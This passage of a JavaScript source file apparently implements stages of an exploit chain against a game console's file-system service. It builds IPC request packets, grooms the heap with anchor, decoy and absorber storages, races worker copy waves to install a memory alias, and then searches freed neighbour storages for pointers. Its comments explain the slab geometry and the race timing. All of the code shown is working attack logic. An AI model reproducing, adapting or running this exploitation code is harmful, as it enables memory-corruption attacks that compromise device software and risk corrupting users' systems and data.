            await verboseLog(formatFailureSuffix(storageSetup));
        }

        return false;
    }

    Object.assign(handles, storageSetup);

    const triggerSetup = await openTriggerHandles({
        helpers, SCRATCH_DIR: scratch.SCRATCH_DIR,
        savedHandle: handles.savedHandle,
        temporaryHandle: handles.temporaryHandle,
        handleResources: handles
    });

    if (!triggerSetup?.ok) {
        ctx.cleanupAttempted = true;
        await log("Could not prepare file handles.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(triggerSetup));
        }

        return false;
    }

    Object.assign(handles, triggerSetup);

    await logMilestone("File-system access and save data are ready.");
    await log("Preparing workers...");

    const buffers = allocatePacketBuffers({
        SCRATCH_DIR: scratch.SCRATCH_DIR,
        canaryPath: scratch.canaryPath
    });

    if (!buffers?.ok) {
        await log("Could not prepare worker buffers.");
        return false;
    }

    ctx.buffers = buffers;
    ctx.renamePathBuffers = {
        guardSource: {address: buffers.guardBuf0, size: 0x301,
            expected: buffers.guardPath},
        guardDestination: {address: buffers.guardBuf1, size: 0x301,
            expected: buffers.guardPathC}
    };

    const packets = buildIpcRequests({
        config,
        canaryBufMem: buffers.canaryBufMem,
        canaryPath: scratch.canaryPath,
        fragmentBufs: buffers.fragmentBufs,
        guardBuf0: buffers.guardBuf0,
        guardBuf1: buffers.guardBuf1,
        triggerBuf: buffers.triggerBuf
    });

    if (!packets?.ok) {
        await log("Could not prepare worker requests.");
        return false;
    }

    ctx.packets = packets;

    const pathPair = await checkPathPair({
        helpers, SCRATCH_DIR: scratch.SCRATCH_DIR,
        guardPath: buffers.guardPath, guardPathC: buffers.guardPathC,
        pktBuf: ctx.pktBuf,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        handleResources: handles
    });

    if (!pathPair?.ok) {
        ctx.cleanupAttempted = true;
        await log("Could not prepare auxiliary storage.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(pathPair));
        }

        return false;
    }

    Object.assign(handles, pathPair);

    const cmifSetup = applyCmifContexts({
        REQ: packets.REQ, clearPkt: packets.clearPkt,
        pinPkt: packets.pinPkt, prePkt: packets.prePkt
    });

    if (!cmifSetup?.ok) {
        await log("Could not prepare worker requests.");
        return false;
    }

    const waveInfrastructure = await prepareWaveInfrastructure({
        config, helpers, REQ: packets.REQ,
        clearPkt: packets.clearPkt,
        pinPkt: packets.pinPkt,
        prePkt: packets.prePkt, rootClones: handles.rootClones,
        saveClones: handles.saveClones,
        rootSession: handles.rootSession,
        scheduling: ctx.rawScheduling,
        storageHandle: handles.storageHandle,
        triggerBuf: buffers.triggerBuf,
        triggerHandle: handles.triggerHandle
    });

    if (!waveInfrastructure?.ok) {
        await log("Could not start the workers.");
        return false;
    }

    ctx.waves = waveInfrastructure;
    await logMilestone("Workers are ready.");
    return true;
}

/** S13: open the candidate storage and read it back before a single copy wave runs. */
async function prepareCandidatePhase(ctx) {
    const {config, handles} = ctx;

    await log("Preparing candidate storage...");

    const candidateReady = true;
    const workerStateSafe = ctx.workerStateSafe === true;

    const rescueExtras = clampStockRescueExtras(ctx.runControl?.stockRescueExtras);
    const rescueMode = rescueExtras > 0;

    ctx.attemptState.stockRescueExtras = rescueExtras;

    let decoy = null;
    let openStorages = countContentStoragesOpen(handles);

    if (rescueMode) {
        const openedDecoy = await openAnchorDecoy({
            pktBuf: ctx.pktBuf,
            rootSession: handles.rootSession
        });

        if (openedDecoy.ok === true) {
            decoy = {group: openedDecoy.group, released: false};
            await log("Anchor decoy: one reservation group held below the anchor for the class-55 slab carve.");
        } else {
            await log("Anchor decoy: open failed (" + (openedDecoy.error || "unknown") +
                "); the rescue attempt continues without the decoy.");
        }
    }

    const anchor = await openCandidateAnchor({
        pktBuf: ctx.pktBuf,
        rootSession: handles.rootSession
    });

    if (!anchor.ok) {
        if (decoy && !decoy.released) {
            decoy.released = true;
            discardAnchorDecoy(decoy.group, ctx.pktBuf);
        }

        await log("Candidate anchor failed: " + anchor.error);
        await stopWithCleanup(ctx, {
            reason: "Candidate anchor reservation group failed; skipping the candidate open.",
            workerStateSafe
        });
        return false;
    }

    ctx.attemptState.anchorGroups = anchor.groups.length;

    let candidate;

    try {
        /*
         * The absorber opens while the anchor group holds its three-page block, right before the
         * candidate: its class-51 chunk is the last stock chunk when the stock spans five opens
         * (the candidate then carves the slab above the anchor), or it carves that slab itself
         * and owns chunk 0, where the shot lands. A carved absorber is released before the
         * candidate open: its chunk 0 returns to the slab, the candidate takes it and the
         * readback answers aliased directly. When it took a stock chunk instead it stays open,
         * the candidate carves chunk 0, and the oracle below still covers a pin landing.
         *
         * A rescue attempt (armed by a previous clean miss) keeps every absorber open and adds
         * extra ones before the candidate: each extra consumes one more class-51 stock chunk,
         * so the candidate or the last extra carves the slab above the anchor. Every primed
         * absorber joins the witness list the cross-read walks. The rescue also holds a decoy
         * reservation group before the anchor and releases it just before the sixth content
         * storage open: the class-55 slab carve that arrives there takes the decoy's block from
         * bin 3 instead of the overflow front, so the class-51 slab still lands directly above
         * the anchor when the stock runs past five opens.
         */
        const absorber = await openAliasAbsorber({
            helpers: ctx.helpers,
            pktBuf: ctx.pktBuf,
            rootSession: handles.rootSession
        });

        ctx.absorber = absorber;
        ctx.attemptState.absorberCarved = absorber.carved === true;
        handles.absorberHandle = absorber.handle || 0;

        if (absorber.handle) {
            openStorages++;
        }

        if (absorber.ok) {
            ctx.attemptState.absorberPrimeHex = absorber.primeHex;
        } else {
            await log("Absorber storage: " + (absorber.handle ? "not primed" : "open failed") +
                " (" + absorber.error + "); continuing without it.");
        }

        if (rescueMode) {
            if (absorber.carved && isVerboseLogging()) {
                await verboseLog("Absorber storage: rescue mode keeps the carved absorber open as a witness.");
            }
        } else if (absorber.carved) {
            await releaseCarvedAbsorber(ctx);
        }

        ctx.attemptState.absorberWitnesses = collectAbsorberWitnesses(ctx);

        if (rescueMode) {
            openStorages = await openRescueAbsorbers(ctx, rescueExtras, openStorages, decoy);
        }

        await releaseDecoyBeforeSixthOpen(ctx, decoy, openStorages);

        candidate = await prepareCandidateStorage({
            config, helpers: ctx.helpers,
            candidateReady,
            pktBuf: ctx.pktBuf,
            rootSession: handles.rootSession,
            storageHandle: handles.storageHandle,
            workerStateSafe
        });
    } finally {
        if (decoy && !decoy.released) {
            decoy.released = true;
            discardAnchorDecoy(decoy.group, ctx.pktBuf);
        }

        await closeCandidateAnchor(anchor.groups, ctx.pktBuf, handles.rootSession);
    }

    ctx.candidate = candidate;

    /*
     * Both traces were read to print the verbose OPEN lines; keeping them costs no IPC and
     * lets the regime line report what the two opens did to the pool in one place.
     */
    ctx.attemptState.candidateOpenCounters = candidate?.openCounters || null;
    ctx.attemptState.baselinesOpenCounters = candidate?.baselinesCounters || null;
    ctx.attemptState.storagePrimeHex = candidate?.storagePrimeHex || null;

    await logMilestone(createCandidateStorageMessage(candidate));

    if (isVerboseLogging()) {
        await verboseLog("Candidate storage: " +
            (candidate?.failureReason || "verified") + " · allocation=" +
            formatHeapDelta(candidate?.allocationCost ?? null));
    }

    if (candidate?.openCounters) {
        if (isVerboseLogging()) {
            await verboseLog("OPEN: label=candidate" +
                formatOpenFootprint(candidate.openCounters.before, candidate.openCounters.after));
        }
    }

    if (candidate?.baselinesCounters) {
        if (isVerboseLogging()) {
            await verboseLog("OPEN: label=readback-baselines" +
                formatOpenFootprint(candidate.baselinesCounters.before, candidate.baselinesCounters.after));
        }
    }

    if (candidate?.storagePrimeCounters && isVerboseLogging()) {
        await verboseLog("OPEN: label=storage-reprime" +
            formatOpenFootprint(candidate.storagePrimeCounters.before, candidate.storagePrimeCounters.after));
    }

    handles.candidateHandle = candidate?.candidateHandle || 0;

    if (!isCandidateStorageSetupUnqualified(candidate)) {
        return true;
    }

    await stopWithCleanup(ctx, {
        reason: "Candidate storage is not fully qualified; skipping cache alias and later phases.",
        workerStateSafe
    });
    return false;
}

/**
 * Close the absorber when it carved the class-51 slab above the anchor: its chunk 0 goes back
 * to the slab, so the candidate open takes the chunk the 0x670 aim lands on and the readback
 * answers aliased directly, as before the absorber existed. The handle and its prime are
 * cleared so no cross-read or cleanup ever touches the closed handle again.
 */
async function releaseCarvedAbsorber(ctx) {
    const handle = ctx.handles.absorberHandle;

    if (!handle) {
        return;
    }

    const result = Number(closeHandle(handle)) >>> 0;

    ctx.handles.absorberHandle = 0;
    ctx.attemptState.absorberPrimeHex = null;

    if (isVerboseLogging()) {
        await verboseLog("Absorber storage: carved the class-51 slab, closed so the candidate takes chunk 0 · result=" +
            formatCode(result) + ".");
    }
}

function clampStockRescueExtras(value) {
    if (!Number.isInteger(value)) {
        return 0;
    }

    return Math.max(0, Math.min(value, STOCK_RESCUE_MAX_EXTRAS));
}

/** Build the absorber witness list the post-copy cross-read walks: the primed handles only. */
function collectAbsorberWitnesses(ctx) {
    const witnesses = [];
    const handle = ctx.handles.absorberHandle;
    const primeHex = ctx.attemptState.absorberPrimeHex;

    if (handle && primeHex) {
        witnesses.push({handle, primeHex, label: "absorber"});
    }

    return witnesses;
}

/**
 * Content storages already open when the candidate phase starts: the primary storage, the
 * auxiliary storage and the pin. The sixth open is where the class-55 slab carve would land
 * three pages above the anchor, so the decoy group is released just before it.
 */
function countContentStoragesOpen(handles) {
    let count = 0;

    if (handles.storageHandle) {
        count++;
    }

    if (handles.auxiliaryStorageHandle) {
        count++;
    }

    if (handles.pinHandle) {
        count++;
    }

    return count;
}

/**
 * Release the decoy group just before the sixth content storage open: its three-page class-13
 * block becomes the bin-3 head the class-55 slab carve takes, so the class-51 slab still carves
 * directly above the anchor. Later opens find the decoy already released and do nothing.
 */
async function releaseDecoyBeforeSixthOpen(ctx, decoy, opensDone) {
    if (!decoy || decoy.released || opensDone < CLASS55_SLAB_CHUNKS) {
        return;
    }

    decoy.released = true;

    await closeAnchorDecoy(decoy.group, ctx.pktBuf, ctx.handles.rootSession);
}

/**
 * Open the extra absorbers a stock rescue attempt spends inside the anchor window. Each one
 * stays open and primed: its stock chunk stays taken until the candidate opens, and its array
 * joins the witness list the copy may land in. A failed open or prime is logged and skipped;
 * an open handle whose prime failed still goes to cleanup. Returns the updated number of
 * content storages open, so the caller can release the decoy before the sixth one.
 */
async function openRescueAbsorbers(ctx, extraCount, opensDone = 0, decoy = null) {
    const handles = ctx.handles;

    if (!Array.isArray(handles.extraAbsorberHandles)) {
        handles.extraAbsorberHandles = [];
    }

    if (!Array.isArray(ctx.attemptState.absorberWitnesses)) {
        ctx.attemptState.absorberWitnesses = [];
    }

    for (let index = 1; index <= extraCount; index++) {
        await releaseDecoyBeforeSixthOpen(ctx, decoy, opensDone);

        const extra = await openAliasAbsorber({
            helpers: ctx.helpers,
            pktBuf: ctx.pktBuf,
            rootSession: handles.rootSession
        });

        if (extra.handle) {
            handles.extraAbsorberHandles.push(extra.handle);
            opensDone++;
        }

        if (extra.ok && extra.primeHex) {
            ctx.attemptState.absorberWitnesses.push({
                handle: extra.handle,
                primeHex: extra.primeHex,
                label: "absorber-" + (index + 1)
            });
        } else {
            await log("Rescue absorber " + (index + 1) + ": " +
                (extra.handle ? "not primed" : "open failed") +
                " (" + extra.error + "); continuing without it.");
        }

        if (isVerboseLogging()) {
            await verboseLog("Rescue absorber " + (index + 1) +
                ": carved=" + (extra.carved ? "yes" : "no") +
                " · handle=" + formatCode(extra.handle || 0) + ".");
        }
    }

    return opensDone;
}

/**
 * The candidate cache entry must be allocated after the qualified pin, so this phase creates the
 * pin first and the copy waves reuse it.
 */
async function prepareDirectPinPhase(ctx) {
    const directState = prepareDirectAliasState(ctx.config);

    ctx.directAliasState = directState;
    ctx.addressCopy = buildAddressCopy(ctx, directState);

    /*
     * Build the native copy-series preparation before the pin and candidate phases, so its
     * resident core and program stay out of the copy window. The copy waves have no host-side
     * series path, so a preparation failure ends the attempt here.
     */
    if (!ctx.waves?.vmCopyExecutor) {
        await stopWithCleanup(ctx, {
            reason: "The VM copy wave executor is unavailable; skipping the copy phase.",
            workerStateSafe: ctx.workerStateSafe === true
        });
        return false;
    }

    try {
        ctx.waves.vmSeriesExecutor = createVmCopySeriesExecutor({
            config: ctx.config,
            gates: ctx.waves.gates,
            waveData: ctx.waves.waveData,
            waveExtra: ctx.waves.waveExtra,
            scheduling: ctx.rawScheduling,
            REQ: ctx.packets.REQ,
            triggerBuf: ctx.buffers.triggerBuf,
            fragmentBufs: ctx.buffers.fragmentBufs,
            dirtyFilePath: ctx.scratch.dirtyFilePath,
            dirtyWriteBuf: directState.dirtyWriteBuf,
            dirtyFileSize: ctx.config.DIRTY_FILE_SIZE
        });

        if (isVerboseLogging()) {
            await verboseLog("VM copy series: native preparation ready");
        }
    } catch (error) {
        ctx.waves.vmSeriesExecutor = null;
        await stopWithCleanup(ctx, {
            reason: "VM copy series preparation failed (" +
                String(error?.message || error) + "); skipping the copy phase.",
            workerStateSafe: ctx.workerStateSafe === true
        });
        return false;
    }

    await log("Creating the pin before the candidate storage...");

    const pin = await installDirectPin({
        config: ctx.config,
        helpers: ctx.helpers,
        copy: ctx.addressCopy,
        dirtyWriteBuf: directState.dirtyWriteBuf,
        dirtyWritePkt: directState.dirtyWritePkt,
        shouldStop: () => ctx.runControl?.stopRequested === true,
        onPinHandle: pinHandle => {
            directState.pinHandle = pinHandle || 0;
            ctx.handles.pinHandle = directState.pinHandle;
        }
    });

    directState.pinHandle = pin.pinHandle || 0;
    ctx.handles.pinHandle = directState.pinHandle;
    directState.pinFirstWaveQualified = pin.pinFirstWaveQualified === true;
    directState.wavesJoined = pin.wavesJoined;
    directState.wavesStarted = pin.wavesStarted;
    directState.workerStateSafe = pin.workerStateSafe === true;
    ctx.workerStateSafe = pin.workerStateSafe === true;
    /* The measured pin cost, not the configured one, so the attempt line carries geometry. */
    ctx.attemptState.pinCost = pin.diagnostics?.persistentBytes ?? null;
    ctx.attemptState.pinWaves = pin.waves;
    ctx.attemptState.warmupWaves = 0;
    /* Kept for the regime line: the pool level that enters the copy phase. */
    ctx.attemptState.pinStateAfter = pin.stateAfter || null;

    if (pin.diagnostics?.learned === true &&
        Number.isSafeInteger(pin.diagnostics.persistentBytes) &&
        ctx.runControl) {
        ctx.runControl.pinCostReference = pin.diagnostics.persistentBytes;
    }

    if (isVerboseLogging()) {
        await verboseLog(formatDirectPinDetails(pin, ctx.config));
    }

    const stoppedByUser = ctx.runControl?.stopRequested === true;

    if (stoppedByUser) {
        ctx.attemptState.stoppedByUser = true;
    }

    if (!pin.ok || stoppedByUser) {
        ctx.attemptState.aliasFailureCause = pin.failureReason;
        let stopReason = "The pin did not qualify before the candidate storage (" +
            (pin.failureReason || "pin-not-qualified").replace(/-/g, " ") +
            "); skipping the copy waves.";

        if (stoppedByUser) {
            stopReason = "The user stopped during pin setup; skipping candidate storage and copy waves.";
        }

        await stopWithCleanup(ctx, {
            reason: stopReason,
            workerStateSafe: ctx.workerStateSafe
        });
        return false;
    }

    await logMilestone("Pin qualified before the candidate storage.");
    await primePinAliasEntry(ctx);
    return true;
}

/**
 * Read the pin's offset-0 block before the copy waves. The header rewrites only a descriptor's
 * key and range, so a primed entry is what makes a header that lands in the pin's array (the
 * candidate sat one chunk above it) a usable alias and a safe post-copy cross-read. Diagnostic:
 * a failed read never stops the attempt.
 */
async function primePinAliasEntry(ctx) {
    const pinHandle = ctx.handles.pinHandle;

    if (!pinHandle) {
        return;
    }

    const prime = ctx.helpers.primeStorageOffsetZero({storageHandle: pinHandle});

    if (prime?.ok === true) {
        ctx.attemptState.pinPrimeHex = prime.hex;

        if (isVerboseLogging()) {
            await verboseLog("Pin storage prime: bytes=" + prime.hex + ".");
        }

        return;
    }

    ctx.attemptState.pinPrimeHex = null;

    if (isVerboseLogging()) {
        await verboseLog("Pin storage prime: failed · detail=" + (prime?.detail || "unknown") + ".");
    }
}

/**
 * Report what the pin wave measured, not just whether it passed. The cost is the
 * dominant term of the marker offset, and the two window figures say how much slack
 * the race had: a console reporting a different cost or a thin slack is a different
 * target profile, not a different offset.
 */
function formatDirectPinDetails(pin, config) {
    const diagnostics = pin.diagnostics || {};
    let text = "Pin: waves=" + pin.pinWaves + " · warmup=0 · qualified=" +
        (pin.pinFirstWaveQualified ? "yes" : "no") +
        " · marker=0x" + Number(config.MARKER_OFFSET || 0).toString(16);

    if (Number.isFinite(diagnostics.persistentBytes)) {
        text += " · cost=" + diagnostics.persistentBytes + "B";

        if (diagnostics.learned === true) {
            text += " (learned; the configured " + diagnostics.priorBytes + "B was a prior)";
        } else if (diagnostics.pending === true) {
            text += " (first sample; the next pin wave has to reproduce it)";
        } else {
            text += " (expected " + diagnostics.expectedBytes + "B)";
        }
    }

    if (Number.isFinite(diagnostics.startOffsetUs) && Number.isFinite(diagnostics.endMarginUs)) {
        text += " · window: canary=" + (diagnostics.windowOk ? "contained" : "not-contained") +
            " (start+" + Math.round(diagnostics.startOffsetUs) +
            "µs, slack+" + Math.round(diagnostics.endMarginUs) + "µs)";
    }

    /*
     * Measured beside the canary, never gated on: the pin window is what a shortened canary
     * would shrink, so the two references have to be compared before either one moves.
     */
    if (diagnostics.bottleneckWindowMeasured) {
        text += " · bottleneck=" + (diagnostics.bottleneckWindowOk ? "contained" : "not-contained") +
            " (start+" + Math.round(diagnostics.bottleneckStartOffsetUs) +
            "µs, slack+" + Math.round(diagnostics.bottleneckEndMarginUs) + "µs)";
    } else {
        text += " · bottleneck=unmeasured";
    }

    /* The heap state that enters the copy phase, taken after the last analysed wave. */
    text += " · state=" + formatHeapCounter(heapCounterAt(pin.stateAfter, 3)) +
        " · c9=" + formatHeapCounter(heapCounterAt(pin.stateAfter, 9));

    if (!pin.ok) {
        text += " · " + (pin.failureReason || "pin-not-qualified");
    }

    return text;
}

/** S14: copy the candidate into the cache alias, then read back through the alias to prove it holds. */
async function installAliasPhase(ctx, aliasSource) {
    const {attemptState, config, helpers, handles} = ctx;

    await logHeapStateBeforeAlias(ctx);

    await log("Installing the memory alias...");

    const aliasStartedAt = Date.now();

    ctx.workerStateSafe = false;
    attemptState.candidateCacheRetirementRequired = true;
    attemptState.cacheRetirementVerified = false;
    attemptState.aliasAttempted = true;

    /*
     * Build the copy bag before the alias step, which reads its packet and wave
     * resources from it. Once the waves have run, the copy results are stamped
     * back into that same bag.
     */
    ctx.addressCopy = buildAddressCopy(ctx, aliasSource);

    let vmCopyPool = null;

    if (ctx.waves?.vmCopyExecutor) {
        const launched = launchVmCopyWavePool(ctx.waves.vmCopyExecutor);

        if (!launched.ok) {
            stopVmCopyWaveExecutor(ctx.waves.vmCopyExecutor);
            await stopWithCleanup(ctx, {
                reason: "VM copy wave pool did not launch (" +
                    (launched.error || "unknown") + "); skipping the copy waves.",
                workerStateSafe: false
            });
            return false;
        }

        vmCopyPool = ctx.waves.vmCopyExecutor;

        if (isVerboseLogging()) {
            await verboseLog("VM copy wave pool: launched " + vmCopyPool.roles.length + " workers");
        }
    }

    let alias;
    let vmPoolStopped = true;

    try {
        alias = await installCacheAlias({
            config,
            helpers,
            copy: ctx.addressCopy,
            waveState: {
                wavesJoined: aliasSource.wavesJoined || 0,
                wavesStarted: aliasSource.wavesStarted || 0,
                workerStateSafe: aliasSource.workerStateSafe === true
            },
            candidateHandle: ctx.candidate.candidateHandle,
            primeHex: ctx.candidate.primeHex,
            renamePathBuffers: ctx.renamePathBuffers,
            shouldStop: () => ctx.runControl?.stopRequested === true
        });
    } finally {
        if (vmCopyPool) {
            const stopped = stopVmCopyWaveExecutor(vmCopyPool);

            vmPoolStopped = stopped.ok === true;

            if (!vmPoolStopped) {
                ctx.workerStateSafe = false;
            }
        }
    }

    if (!vmPoolStopped) {
        alias.workerStateSafe = false;

        if (isVerboseLogging()) {
            await verboseLog("VM copy wave pool did not stop cleanly");
        }
    }

    const aliasElapsedMs = Date.now() - aliasStartedAt;

    ctx.alias = alias;
    ctx.workerStateSafe = alias?.workerStateSafe === true;

    if (alias?.primeHex) {
        ctx.candidate.primeHex = alias.primeHex;
    }

    if (Array.isArray(alias?.heldBursts) && alias.heldBursts.length) {
        attemptState.classPageBursts = {bursts: alias.heldBursts, pktBuf: ctx.pktBuf};
    }

    attemptState.aliasStepsCompleted = alias?.copyStepsCompleted || 0;
    attemptState.aliasFailureCause = alias?.copyFailureReason || null;
    attemptState.copyWaves = alias?.copyWavesTotal || 0;
    attemptState.canaryFlipWaves = alias?.canaryFlipWaves ?? null;
    attemptState.canaryTypeFlipWaves = alias?.canaryTypeFlipWaves ?? null;
    attemptState.canaryReadFailWaves = alias?.canaryReadFailWaves ?? null;
    attemptState.copyEndState = alias?.copyEndState || null;
    attemptState.attemptWaves = alias?.wavesJoined || 0;
    attemptState.copyGroupDelta = alias?.copyGroupDelta ?? null;
    handles.pinHandle = alias?.pinHandle || handles.pinHandle || 0;
    stampAliasResults(ctx.addressCopy, alias);

    const classPageBurstSummary = formatClassPageBurstSummary(alias?.classPageBurstTarget,
                                                              alias?.classPageBurstsHeld);

    if (classPageBurstSummary) {
        log(classPageBurstSummary).catch(() => {});
    }

    const installResult = formatAliasInstallResult(alias);

    if (installResult) {
        await logMilestone(installResult);
    }

    if (isVerboseLogging()) {
        await verboseLog(formatAliasResult(alias) +
            formatAliasTiming(aliasElapsedMs));
    }

    /*
     * The thaw waits for the neighbor openings: the game must not get the ~400 ms it used to
     * take back the blocks the copy waves freed while the release storages are prepared
     * (ALIAS-48). runPointerSearchPhase thaws right after prepareReleaseNeighbors; the attempt
     * cleanup still thaws on every exit path.
     */

    if (alias?.stoppedByUser || ctx.runControl?.stopRequested) {
        attemptState.stoppedByUser = true;
        await stopWithCleanup(ctx, {
            reason: "Stopped by user during memory alias after the current wave; remaining copy steps were skipped.",
            candidateCacheNeedsRetirement:
                Boolean(alias?.candidateCacheNeedsRetirement),
            workerStateSafe: alias?.workerStateSafe === true
        });
        return false;
    }

    if (!await confirmAliasReadback(ctx, alias)) {
        return false;
    }

    if (!alias?.ok || !alias.aliasInstalled) {
        await stopWithCleanup(ctx, {
            reason: "Cache alias installation was incomplete; skipping memory search and address qualification.",
            candidateCacheNeedsRetirement:
                Boolean(alias?.candidateCacheNeedsRetirement),
            workerStateSafe: alias?.workerStateSafe === true
        });
        return false;
    }

    return true;
}

/** S15 to S17: open the release neighbors, snapshot the heap, then look for the pointer changes. */
async function runPointerSearchPhase(ctx) {
    const {config, helpers, handles} = ctx;

    await log("Preparing memory search...");

    const releaseSetup = await prepareReleaseNeighbors({
        aliasInstalled: ctx.alias.aliasInstalled,
        candidateHandle: handles.candidateHandle,
        config, copyStepsCompleted: ctx.alias.copyStepsCompleted,
        rootSession: handles.rootSession
    });

    /*
     * Observation only: what the neighbor openings left in the heap, before the thaw. The
     * window's fertility tracks the post-attempt level more than the start; this line fills
     * the gap between `start` and `before-alias` the ATTEMPT STATE line already carries.
     */
    if (isVerboseLogging()) {
        const afterOpenCounters = readAllocationCounters(handles.rootSession, ctx.pktBuf);
        const afterOpenC3 = heapCounterAt(afterOpenCounters, 3);
        const afterOpenC5 = heapCounterAt(afterOpenCounters, 5);
        const startC3 = heapCounterAt(ctx.heapBaseline, 3);
        const startC5 = heapCounterAt(ctx.heapBaseline, 5);
        let deltaC3 = null;
        let deltaC5 = null;

        if (afterOpenC3 !== null && startC3 !== null) {
            deltaC3 = afterOpenC3 - startC3;
        }

        if (afterOpenC5 !== null && startC5 !== null) {
            deltaC5 = afterOpenC5 - startC5;
        }

        await verboseLog("Heap after neighbor openings: state=" + formatHeapCounter(afterOpenC3) +
            "; delta-vs-start-c3=" + formatHeapDelta(deltaC3) +
            "; counter5=" + formatHeapCounter(afterOpenC5) +
            "; delta-vs-start-c5=" + formatHeapDelta(deltaC5));
    }

    /*
     * The neighbor openings ran under the freeze; the snapshot capture and the sweep run on the
     * live game as before.
     */
    await thawThreadFreeze(ctx.attemptState, "the neighbor openings");

    if (!releaseSetup?.ok) {
        await log("Could not prepare memory search.");
        await stopWithCleanup(ctx, {
            reason: "Neighbor storage setup failed; skipping heap and address scans.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    handles.extraStorages = releaseSetup.extraStorages || [];

    if (!releaseSetup.eligible) {
        await log("Memory search is unavailable.");
        await stopWithCleanup(ctx, {
            reason: "Neighbor scan is ineligible; skipping heap snapshot, pointer search, address qualification and promotion.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    await log("Memory search is ready.");

    if (isVerboseLogging()) {
        await verboseLog(formatReleaseSetupDetails(releaseSetup));
    }

    ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
        afterStorages: probeAliasSlotZero(ctx)};
    await log("Capturing a memory snapshot...");

    const baseline = await captureReleaseBaseline({
        config, candidateHandle: handles.candidateHandle,
        primeHex: ctx.candidate.primeHex, helpers
    });

    if (!baseline?.snapshotOk) {
        await log("Memory snapshot could not be verified.");

        if (isVerboseLogging()) {
            await verboseLog(formatBaselineFailureDetails(baseline));
        }

        await stopWithCleanup(ctx, {
            reason: "The memory snapshot did not pass its readback checks; skipping the memory scan.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    await log("Memory snapshot captured.");
    ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
        afterCapture: probeAliasSlotZero(ctx)};

    if (isVerboseLogging()) {
        await verboseLog(formatAliasProbeLine(ctx.attemptState.aliasProbe));
    }

    await log("Searching memory for candidates...");

    const release = await releaseNeighborsAndFindPointers({
        config, candidateHandle: handles.candidateHandle,
        primeHex: ctx.candidate.primeHex,
        extraStorages: releaseSetup.extraStorages,
        baseline, helpers
    });

    handles.extraStorages = release?.extraStorages ||
        releaseSetup.extraStorages || [];

    /*
     * The sweep closes one neighbour per round, so it can evict the descriptor the alias
     * lives in. Retrying the sweep without redoing the copy only works if the alias is still
     * there afterwards, and this is the value that says so.
     */
    ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
        afterSweep: probeAliasSlotZero(ctx)};

    if (isVerboseLogging()) {
        await verboseLog("Alias probe after sweep: " + ctx.attemptState.aliasProbe.afterSweep + ".");
    }

    await logPointerSearchVerdict(release);

    if (!release?.ok) {
        await stopWithCleanup(ctx, {
            reason: "Pointer scan failed; skipping address qualification and promotion.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    if (!release.pointerCandidates?.length) {
        /*
         * A blind sweep is a hit whose window holds no live FS structure: every close changed
         * nothing, so no later stage can run on it. A re-sweep re-opens a neighbourhood and
         * releases it again (one second, no wave); its yield is expected low because the second
         * batch mostly recycles the first batch's freed blocks, and its log line says whether
         * that recycling is real. Then the next attempt takes over (ALIAS-48).
         */
        const resweepEligible = Number(config.BLIND_RESWEEP_ATTEMPTS) > 0 &&
            ctx.attemptState.aliasProbe.afterSweep === "aliased";
        const resweep = resweepEligible ? await runBlindResweepPhase(ctx, baseline) : null;

        /*
         * The second sweep closed six more storages, so the probe re-reads the entry that sweep
         * left behind: the success path keeps its record current, and the blind path gates its
         * failure reason on it.
         */
        if (resweep) {
            ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
                afterSweep: probeAliasSlotZero(ctx)};

            if (isVerboseLogging()) {
                await verboseLog("Alias probe after sweep: " + ctx.attemptState.aliasProbe.afterSweep + ".");
            }
        }

        if (resweep?.ok && resweep.release?.pointerCandidates?.length) {
            ctx.release = resweep.release;
            return true;
        }

        /*
         * The attempt loop reads `searchBlind` to grant its extra attempts: a run whose alias
         * died is an ordinary miss and must not earn them. The header guard keeps a dirty entry
         * on the stop path, where cleanup refuses to retire it and asks for a reboot instead.
         */
        if (ctx.attemptState.aliasProbe.afterSweep === "aliased" &&
            ctx.addressCopy?.addressHeaderDirty !== true) {
            ctx.attemptState.searchBlind = true;
            ctx.attemptState.addressFailureReason = "no-pointer-candidates";
        }

        await stopWithCleanup(ctx, {
            reason: "No qualified pointer candidates; skipping address qualification and promotion.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    ctx.release = release;
    return true;
}

/**
 * One re-run of the release search, on an attempt whose first sweep found nothing.
 *
 * The alias is still installed (the post-sweep probe said so), so this re-uses the sweep
 * machinery against a fresh neighbourhood instead of re-firing the copy waves: open
 * storages, prime them, snapshot through the alias, close them one by one. Every operation
 * is one the first sweep already ran in this state, so no new risk class enters here. The
 * baseline buffers are re-used, because the sweep leaves both pages live and a second
 * 2 MiB pair would double the search's memory for no measurement gain.
 */
async function runBlindResweepPhase(ctx, baseline) {
    const {config, helpers, handles} = ctx;

    await log("The sweep found no candidates; re-sweeping once with a fresh neighbourhood...");

    const releaseSetup = await prepareReleaseNeighbors({
        aliasInstalled: ctx.alias.aliasInstalled,
        candidateHandle: handles.candidateHandle,
        config, copyStepsCompleted: ctx.alias.copyStepsCompleted,
        rootSession: handles.rootSession
    });

    if (!releaseSetup?.ok || !releaseSetup.eligible) {
        await log("Re-sweep skipped: the neighbourhood could not be opened (" +
            (releaseSetup?.failureReason || "not eligible") + ").");
        return {ok: false};
    }

    handles.extraStorages = releaseSetup.extraStorages || [];

    const resweepBaseline = await captureReleaseBaseline({
        config, candidateHandle: handles.candidateHandle,
        primeHex: ctx.candidate.primeHex, helpers,
        reuse: {previousBuffer: baseline.previousBuffer,
            currentBuffer: baseline.currentBuffer}
    });

    if (!resweepBaseline?.snapshotOk) {
